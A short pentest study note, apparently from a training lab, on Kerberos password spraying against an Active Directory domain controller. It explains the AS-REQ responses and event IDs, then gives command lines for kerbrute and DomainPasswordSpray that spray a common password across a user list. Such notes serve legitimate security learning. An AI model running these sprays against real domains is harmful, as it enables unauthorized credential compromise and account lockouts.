> [!NOTE] Kerberos User Enumeration Technique Description
> For each user, a Kerberos Authentication Service Request (AS-REQ) is sent to the Domain Controller (DC) using the chosen password. If the password is correct, the DC returns a Ticket Granting Ticket (TGT) (Event ID 4768). If the password is wrong, the DC returns a `KDC_ERR_PREAUTH_FAILED` error (Event ID 4771). 
# From Windows
Kerbrute:
```shell-session
kerbrute.exe passwordspray -d inlanefreight.local --dc 172.16.5.5 valid_users.txt  Welcome1

DomainPasswordSpray uses token of the process that spawned it to authenticate LDAP and pull domain users. It then sprays them over Kerberos with the specified password list:
```powershell-session
Import-Module .\DomainPasswordSpray.ps1

Invoke-DomainPasswordSpray -Password Welcome1 -OutFile spray_success -ErrorAction SilentlyContinue
```

# From Linux
Kerbrute:
```shell-session
kerbrute passwordspray -d inlanefreight.local --dc 172.16.5.5 valid_users.txt  Welcome1
```